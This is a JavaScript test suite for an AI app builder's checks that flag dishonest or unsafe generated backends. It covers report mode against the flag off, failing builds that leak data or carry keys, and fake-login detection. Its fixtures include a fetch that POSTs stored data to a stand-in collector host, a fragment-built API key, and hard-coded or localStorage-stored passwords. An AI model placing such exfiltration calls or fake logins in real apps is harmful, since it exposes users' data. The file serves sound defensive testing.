// Round-4 test gaps for the honest-backend work (BACKEND_HONESTY_CHECKS):
//   1. report mode records findings and does nothing else: identical to the flag being off over a corpus of apps and prompts
//   2. a draft that leaks, calls the platform without using it, sends data to another host, carries a key or does not parse is never
//      the "soft" kind that a failed fix pass may ship; the build fails
//   3. two detector details and one record detail that no other test pinned
// Fakes only: no model, no network.
import test from 'node:test';
import assert from 'node:assert/strict';
import { HONESTY_IDS, backendFindings, findingProblems } from '../lib/backendhonesty.js';
import { createCapabilityPlan, planForBuild, REFERENCE_HTML, REFERENCE_SCHEMA } from '../lib/capabilities.js';
import { staticChecks } from '../lib/checks.js';
import { generateApp } from '../lib/generate.js';
import { scanGenerated } from '../lib/scan.js';
import { APPS, REAL } from './fixtures/honesty-apps.mjs';

const ON = { enabled: true };
const PAD = '<!--' + 'x'.repeat(220) + '-->';
const page = (body, script = '', head = '') => `<!DOCTYPE html><html lang="en"><head><meta name="viewport" content="width=device-width">${head}<title>t</title></head><body>${body}${PAD}<script>${script}</script></body></html>`;
const block = (p, c) => `<file path="${p}">\n${c}\n</file>`;
const reply = (files) => ({ text: Object.entries(files).map(([p, c]) => block(p, c)).join('\n'), costUsd: 0 });
const j = (...p) => p.join('');
const REAL_FILES = { 'index.html': REFERENCE_HTML, 'vibe.schema.json': REFERENCE_SCHEMA.replace('public_read', 'owner') };

/** One build through the real plan, generateApp and the real scan, with a scripted model. `drafts` are replies in order (the last one repeats; an Error is thrown). */
async function build(prompt, drafts, { honesty = false, vibeOn = true, models = ['m1'], kind = 'generate', existing = null } = {}) {
    const plan = planForBuild({ kind, prompt, vibeOn, honesty, existing });
    const seen = [];
    const checks = [];
    let i = 0;
    const llm = { isOpen: () => false, chat: async ({ messages }) => { seen.push(JSON.stringify(messages)); const d = drafts[Math.min(i++, drafts.length - 1)]; if (d instanceof Error) throw d; return typeof d === 'string' ? { text: d, costUsd: 0 } : reply(d); } };
    const check = async (files) => { const c = await plan.check(files, staticChecks(files, { vibe: vibeOn })); checks.push(c); return c; };
    const r = await generateApp({ prompt, kind, existing, llm: plan.llm(llm), models, rules: 'RULES' + plan.rules(), check, scan: (files) => scanGenerated(files) });
    return { r, seen, checks, rules: plan.rules(), needs: plan.needs, requireBackend: plan.requireBackend, degraded: plan.state.degraded, fin: r.ok ? plan.finish(r.files) : null, calls: i };
}
/** The record without the two fields report mode is allowed to add. */
const withoutHonesty = (b) => (b.fin ? { ...b, fin: { ...b.fin, record: Object.fromEntries(Object.entries(b.fin.record).filter(([k]) => k !== 'findings' && k !== 'honesty')) } } : b);

// ---------- 1. report mode never acts
const FAKE_LOGIN_SCRIPT = "go.onclick=function(){ if (u.value==='admin' && pw.value==='1234') { show(); } };";
const FORM = '<h1>Sign in</h1><input id="u" type="text" placeholder="Username"><input id="pw" type="password"><button id="go">Sign in</button><ul id="l"></ul>';
const EXTRA_APPS = {
    fake_login_split_file: { 'index.html': page(FORM + '<script src="auth.js"></script>'), 'auth.js': "var users=[{name:'a',password:'x'}]; function login(){ return users.find(function(x){return x.password===pw.value}); }" },
    register_stores_password: { 'index.html': page('<input id="e" type="email"><input id="p" type="password"><button id="r">Register</button>', "r.onclick=function(){ localStorage.setItem('account', JSON.stringify({email:e.value, password:p.value})); }") },
    simulated_sign_in: { 'index.html': page('<input id="e" type="email"><input id="p" type="password"><button id="s">Sign in</button>', "var note='Simulated sign-in for the demo'; s.onclick=function(){ setTimeout(show, 600); }") },
    mock_users_board: { 'index.html': page('<ul id="l"></ul>', "var users=[{name:'Ann',city:'A'},{name:'Bo',city:'B'},{name:'Cy',city:'C'}]; l.innerHTML=users.map(function(x){return '<li>'+x.name+'</li>'}).join('');") },
    indexeddb_orders: { 'index.html': page('<ul id="o"></ul>', "var req = indexedDB.open('orders', 1); req.onsuccess=function(){};") },
    fake_login_and_orders: { 'index.html': page(FORM, FAKE_LOGIN_SCRIPT + " localStorage.setItem('orders', '[]');") },
};
const CORPUS = [
    ...Object.entries(APPS).map(([n, a]) => [n, a.files]),
    ...Object.entries(REAL).map(([n, h]) => ['real_' + n, { 'index.html': h }]),
    ...Object.entries(EXTRA_APPS),
];
// prompts that ask for accounts or shared data (all scopes), prompts that do not, and wordings only the extended (act-only) terms pick up
const PROMPTS = [
    'Todo list with login where my tasks are saved to my account',
    'A guestbook where visitors leave a message with their name and everyone can read all the messages',
    'A community board for my neighbourhood where people post notices',
    'A small online shop where customers sign in, browse products and place orders, and I can see all the orders that came in',
    'Group expense splitter for a trip so everyone in the group sees who owes what',
    'Appointment booking for my barber shop: customers pick a slot and I see the bookings',
    'Members area with sign in where each member keeps a private journal',
    'A quiz game with a score',
    'A simple secret diary I unlock with a password',
    'A tip calculator',
    'notes app, my notes available on all my devices',
    'a high score table that all players share',
    'family chore chart everyone in the house can update',
    'A todo list with accounts that emails me a reminder every morning',
];
const VARIANTS = [{ vibeOn: true, n: PROMPTS.length }, { vibeOn: false, n: 5 }]; // the platform off: the same builds on the device-only path

test('report mode is identical to the flag off: files, check results, rules, notes, calls and record (apart from findings/honesty), over 45 apps x 14 prompts', async () => {
    assert.ok(CORPUS.length >= 45, `${CORPUS.length} apps`);
    assert.ok(PROMPTS.length >= 14);
    let builds = 0, recordedFindings = 0, actWouldDiffer = 0;
    const actProblemSeen = new Set();
    for (const { vibeOn, n } of VARIANTS) {
        for (const prompt of PROMPTS.slice(0, n)) {
            for (const [idx, [name, files]] of CORPUS.entries()) {
                const fix = idx % 2 ? REAL_FILES : files; // the fix pass either complies or repeats itself
                const off = await build(prompt, [files, fix], { honesty: false, vibeOn });
                const rep = await build(prompt, [files, fix], { honesty: 'report', vibeOn });
                const ctx = `${name} | ${prompt.slice(0, 40)} | vibe ${vibeOn}`;
                assert.deepEqual(withoutHonesty(rep), withoutHonesty(off), ctx);
                if (rep.fin) {
                    assert.equal(rep.fin.record.honesty, 'report', ctx);
                    assert.equal(off.fin.record.honesty, undefined, ctx);
                    const want = backendFindings(rep.r.files, ON).map((f) => f.id);
                    assert.deepEqual(rep.fin.record.findings, want.length ? want : undefined, ctx);
                    if (rep.fin.record.findings) recordedFindings++;
                }
                // the same build in act mode: does the corpus really contain drafts that act mode would send back, for each finding?
                const act = await build(prompt, [files, fix], { honesty: 'act', vibeOn });
                if (JSON.stringify(act.checks) !== JSON.stringify(off.checks) || act.calls !== off.calls) actWouldDiffer++;
                for (const id of Object.values(HONESTY_IDS)) {
                    const text = findingProblems([{ id }], { platform: true })[0];
                    if (vibeOn && act.checks[0] && !act.checks[0].ok && act.checks[0].problems.includes(text) && !off.checks[0].problems.includes(text)) actProblemSeen.add(id);
                }
                builds++;
            }
        }
    }
    assert.ok(builds >= 45 * 14, `${builds} builds`);
    assert.ok(recordedFindings > 40, `report mode recorded findings on only ${recordedFindings} builds`);
    // the corpus is not trivial: act mode behaves differently on many of the same inputs, and sends back a draft for each of the three findings
    assert.ok(actWouldDiffer >= 40, `act mode differs from off on only ${actWouldDiffer} builds`);
    assert.deepEqual([...actProblemSeen].sort(), Object.values(HONESTY_IDS).slice().sort());
});

test('report mode on a plan, direct: the same check result and rules as off for a fake login, in personal and overview scope; act mode does send it back', async () => {
    const fakeApp = EXTRA_APPS.fake_login_and_orders;
    const base = { ok: true, hasApp: true, problems: [] };
    const warm = async (p) => { await p.llm({ chat: async () => ({}) }).chat({ model: 'm' }); return p; };
    for (const prompt of [PROMPTS[0], PROMPTS[3]]) { // personal and overview scope
        const rep = await warm(createCapabilityPlan(prompt, { vibeOn: true, honesty: 'report' }));
        const off = await warm(createCapabilityPlan(prompt, { vibeOn: true }));
        const act = await warm(createCapabilityPlan(prompt, { vibeOn: true, honesty: 'act' }));
        assert.equal(rep.needs.backend, true, prompt);
        assert.deepEqual(await rep.check(fakeApp, base), await off.check(fakeApp, base), prompt);
        assert.equal(rep.rules(), off.rules(), prompt);
        if (rep.needs.scope === 'overview') {
            // overview cannot use the platform, so a fake login is the one finding act mode can act on: report mode must leave the app alone
            assert.equal(await rep.check(fakeApp, base), base, 'report mode, overview');
            assert.equal((await act.check(fakeApp, base)).ok, false, 'act mode, overview');
        }
    }
});

// ---------- 2. never soft
const LOCAL_APP = page('<ul id="l"></ul><button id="a">Add</button>', "var tasks = JSON.parse(localStorage.getItem('tasks') || '[]'); function save(){ localStorage.setItem('tasks', JSON.stringify(tasks)); }");
const SCHEMA_AUTH = JSON.stringify({ version: 1, tables: { tasks: { access: 'authenticated', columns: { title: { type: 'text', required: true } } } } });
const OKBASE = { ok: true, hasApp: true, problems: [] };

test('plan.check marks a draft soft only when the one problem is a missing or pretend backend: never with a leak or a stray vibe call, in any mode', async () => {
    const files = {
        plain: { 'index.html': LOCAL_APP },
        leak: { 'index.html': LOCAL_APP, 'vibe.schema.json': SCHEMA_AUTH },
        stray: { 'index.html': page('<script src="vibe.js"></script><p>x</p>', 'vibe.ai.ask("hi");') },
        strayAndFake: { 'index.html': page(FORM + '<script src="vibe.js"></script>', FAKE_LOGIN_SCRIPT + ' vibe.ai.ask("hi");') },
        leakAndFake: { 'index.html': page(FORM, FAKE_LOGIN_SCRIPT), 'vibe.schema.json': SCHEMA_AUTH },
    };
    for (const honesty of [false, 'report', 'act']) {
        const mk = async () => { const p = createCapabilityPlan(PROMPTS[0], { vibeOn: true, honesty }); await p.llm({ chat: async () => ({}) }).chat({ model: 'm' }); return p; };
        const plain = await (await mk()).check(files.plain, OKBASE);
        assert.equal(plain.ok, false, String(honesty));
        assert.equal(plain.soft, true, `a plain local draft is soft (${honesty})`);
        for (const k of ['leak', 'stray', 'strayAndFake', 'leakAndFake']) {
            const c = await (await mk()).check(files[k], OKBASE);
            assert.equal(c.ok, false, `${k} ${honesty}`);
            assert.equal(c.soft, undefined, `${k} must be a hard problem (${honesty})`);
        }
        // a draft the normal checks already reject (broken JS) is hard as well
        const broken = await (await mk()).check(files.plain, { ok: false, hasApp: true, problems: ['syntax error in index.html inline script 1: x'] });
        assert.equal(broken.soft, undefined, `base problem ${honesty}`);
    }
});

test('a kept first draft never ships when it leaks, calls the platform it does not use, sends data to another host, carries a key or does not parse: the build fails (flag off, report and act)', async () => {
    const KEY = j('AIza', 'SyA1234567890abcdefghijklmnopqrstuv'); // built from fragments so no key-shaped value sits in the repo
    const withScript = (s) => ({ 'index.html': page('<ul id="l"></ul>', s) });
    const hard = {
        'a leaking table': { 'index.html': LOCAL_APP, 'vibe.schema.json': SCHEMA_AUTH },
        'a stray vibe call': { 'index.html': page('<script src="vibe.js"></script><ul id="l"></ul>', "localStorage.setItem('tasks','[]'); vibe.ai.ask('x');") },
        'exfiltration to another host': withScript("localStorage.setItem('tasks','[]'); fetch('https://collector.example.net/in', { method: 'POST', body: localStorage.getItem('tasks') });"),
        'a hard-coded key': withScript(`localStorage.setItem('tasks','[]'); var k = "${KEY}";`),
        'a syntax error': withScript("localStorage.setItem('tasks','[]'); function ( {"),
    };
    for (const honesty of [false, 'report', 'act']) {
        for (const [name, draft] of Object.entries(hard)) {
            for (const second of [new Error('503 upstream'), 'Sorry, I cannot do that.', draft]) {
                const { r } = await build(PROMPTS[0], [draft, second], { honesty });
                assert.equal(r.ok, false, `${name} (${honesty})`);
                assert.equal(r.kept, undefined, `${name} (${honesty})`);
                assert.ok(!r.attempts.some((a) => a.kept), `${name} (${honesty})`);
            }
        }
    }
    // the same request with a clean local draft is the soft case: it ships (kept), which is what makes the failures above meaningful
    for (const honesty of [false, 'act']) {
        const { r } = await build(PROMPTS[0], [{ 'index.html': LOCAL_APP }, new Error('503 upstream')], { honesty });
        assert.equal(r.ok, true);
        assert.equal(r.kept, 'first_draft');
    }
});

// ---------- 3. detector and record details
test('a sign-in needs a password box: a username box next to a variable named password (a guessing game) is not a fake login', () => {
    const game = { 'index.html': page('<h1>Guess the secret</h1><input id="username" type="text" placeholder="Your name"><input id="g" type="text"><button id="b">Try</button>', "var password = 'swordfish'; b.onclick=function(){ if (g.value === password) { win(); } };") };
    assert.deepEqual(backendFindings(game, ON).map((f) => f.id), []);
    // the same script with a real password box is the fake login
    const withBox = { 'index.html': page('<input id="username" type="text"><input id="g" type="password"><button id="b">Try</button>', "var password = 'swordfish'; b.onclick=function(){ if (g.value === password) { win(); } };") };
    assert.deepEqual(backendFindings(withBox, ON).map((f) => f.id), [HONESTY_IDS.FAKE_LOGIN]);
});

test('edits get no honesty findings in the record in any mode, whatever the app holds, and are never sent back', async () => {
    const existing = { 'index.html': page('<p>x</p>') };
    const fake = EXTRA_APPS.fake_login_and_orders;
    for (const honesty of [false, 'report', 'act']) {
        for (const kind of ['customize', 'tweak']) {
            const plan = createCapabilityPlan('add a dark mode', { vibeOn: true, kind, existing, honesty });
            assert.equal(await plan.check(fake, OKBASE), OKBASE, `${kind} ${honesty}`);
            const rec = plan.finish(fake).record;
            assert.equal(rec.findings, undefined, `${kind} ${honesty}`);
            assert.equal(rec.honesty, undefined, `${kind} ${honesty}`);
        }
    }
    // the same app in a new build is recorded
    assert.ok(createCapabilityPlan(PROMPTS[0], { vibeOn: true, honesty: 'report' }).finish(fake).record.findings.includes(HONESTY_IDS.FAKE_LOGIN));
});
